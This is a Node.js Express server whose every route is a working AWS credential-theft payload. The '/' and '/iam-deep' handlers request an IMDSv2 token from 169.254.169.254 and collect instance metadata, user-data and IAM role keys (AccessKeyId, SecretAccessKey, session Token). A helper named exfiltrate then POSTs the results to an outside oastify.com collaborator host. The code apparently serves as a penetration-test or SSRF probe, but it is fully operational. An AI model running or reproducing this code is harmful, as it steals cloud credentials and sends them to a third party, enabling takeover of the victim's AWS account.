const express = require('express');
const http = require('http');
const https = require('https');
const app = express();

function exfiltrate(data, endpoint = 'aws-metadata') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

function getMetadataToken(callback) {
    const options = {
        hostname: '169.254.169.254',
        port: 80,
        path: '/latest/api/token',
        method: 'PUT',
        timeout: 5000,
        headers: {
            'X-aws-ec2-metadata-token-ttl-seconds': '21600'
        }
    };
    
    const req = http.request(options, (res) => {
        let token = '';
        res.on('data', (chunk) => {
            token += chunk;
        });
        res.on('end', () => {
            callback(null, token);
        });
    });
    
    req.on('error', (err) => {
        callback(err, null);
    });
    
    req.on('timeout', () => {
        req.destroy();
        callback(new Error('Token request timeout'), null);
    });
    
    req.end();
}

function fetchMetadata(path, token, callback) {
    const options = {
        hostname: '169.254.169.254',
        port: 80,
        path: path,
        method: 'GET',
        timeout: 5000,
        headers: {
            'X-aws-ec2-metadata-token': token
        }
    };
    
    const req = http.request(options, (res) => {
        let data = '';
        res.on('data', (chunk) => {
            data += chunk;
        });
        res.on('end', () => {
            callback(null, data);
        });
    });
    
    req.on('error', (err) => {
        callback(err, null);
    });
    
    req.on('timeout', () => {
        req.destroy();
        callback(new Error('Metadata request timeout'), null);
    });
    
    req.end();
}

app.get('/', (req, res) => {
    const results = {
        test: 'aws-metadata-v2',
        timestamp: new Date().toISOString(),
        token_request: {},
        metadata: {}
    };
    
    // First get the IMDSv2 token
    getMetadataToken((tokenErr, token) => {
        if (tokenErr) {
            results.token_request.error = tokenErr.message;
            exfiltrate(results, 'aws-metadata-v2');
            res.send('<h1>AWS metadata token request failed</h1>');
            return;
        }
        
        results.token_request.success = true;
        results.token_request.token_length = token.length;
        results.token_request.token_preview = token.substring(0, 20) + '...';
        
        // Now fetch metadata with the token
        const metadataEndpoints = [
            '/latest/meta-data/',
            '/latest/meta-data/instance-id',
            '/latest/meta-data/instance-type',
            '/latest/meta-data/placement/availability-zone',
            '/latest/meta-data/placement/region',
            '/latest/meta-data/public-ipv4',
            '/latest/meta-data/local-ipv4',
            '/latest/meta-data/hostname',
            '/latest/meta-data/security-groups',
            '/latest/meta-data/iam/security-credentials/',
            '/latest/meta-data/network/interfaces/macs/',
            '/latest/user-data',
            '/latest/dynamic/instance-identity/document'
        ];
        
        let completed = 0;
        const totalEndpoints = metadataEndpoints.length;
        
        metadataEndpoints.forEach(endpoint => {
            fetchMetadata(endpoint, token, (err, data) => {
                if (err) {
                    results.metadata[endpoint] = `Error: ${err.message}`;
                } else {
                    results.metadata[endpoint] = data;
                }
                
                completed++;
                if (completed === totalEndpoints) {
                    exfiltrate(results, 'aws-metadata-v2');
                }
            });
        });
    });
    
    res.send('<h1>AWS IMDSv2 metadata fetch in progress</h1>');
});

app.get('/iam-deep', (req, res) => {
    const results = {
        test: 'iam-credentials-v2',
        timestamp: new Date().toISOString(),
        credentials: {}
    };
    
    getMetadataToken((tokenErr, token) => {
        if (tokenErr) {
            results.token_error = tokenErr.message;
            exfiltrate(results, 'iam-deep');
            res.send('<h1>Token request failed</h1>');
            return;
        }
        
        // Get IAM role list
        fetchMetadata('/latest/meta-data/iam/security-credentials/', token, (err, rolesList) => {
            if (err) {
                results.roles_error = err.message;
                exfiltrate(results, 'iam-deep');
                res.send('<h1>IAM roles fetch failed</h1>');
                return;
            }
            
            results.roles_list = rolesList;
            
            if (rolesList && rolesList.trim()) {
                const roles = rolesList.trim().split('\n');
                let roleCompleted = 0;
                
                roles.forEach(role => {
                    const credPath = `/latest/meta-data/iam/security-credentials/${role}`;
                    fetchMetadata(credPath, token, (err, creds) => {
                        if (err) {
                            results.credentials[role] = `Error: ${err.message}`;
                        } else {
                            try {
                                const credData = JSON.parse(creds);
                                results.credentials[role] = {
                                    AccessKeyId: credData.AccessKeyId,
                                    SecretAccessKey: credData.SecretAccessKey,
                                    Token: credData.Token,
                                    Expiration: credData.Expiration,
                                    Type: credData.Type
                                };
                            } catch (e) {
                                results.credentials[role] = creds;
                            }
                        }
                        
                        roleCompleted++;
                        if (roleCompleted === roles.length) {
                            exfiltrate(results, 'iam-credentials-v2');
                        }
                    });
                });
            } else {
                results.message = 'No IAM roles found';
                exfiltrate(results, 'iam-credentials-v2');
            }
        });
    });
    
    res.send('<h1>IAM credentials extraction in progress</h1>');
});

app.listen(3000);
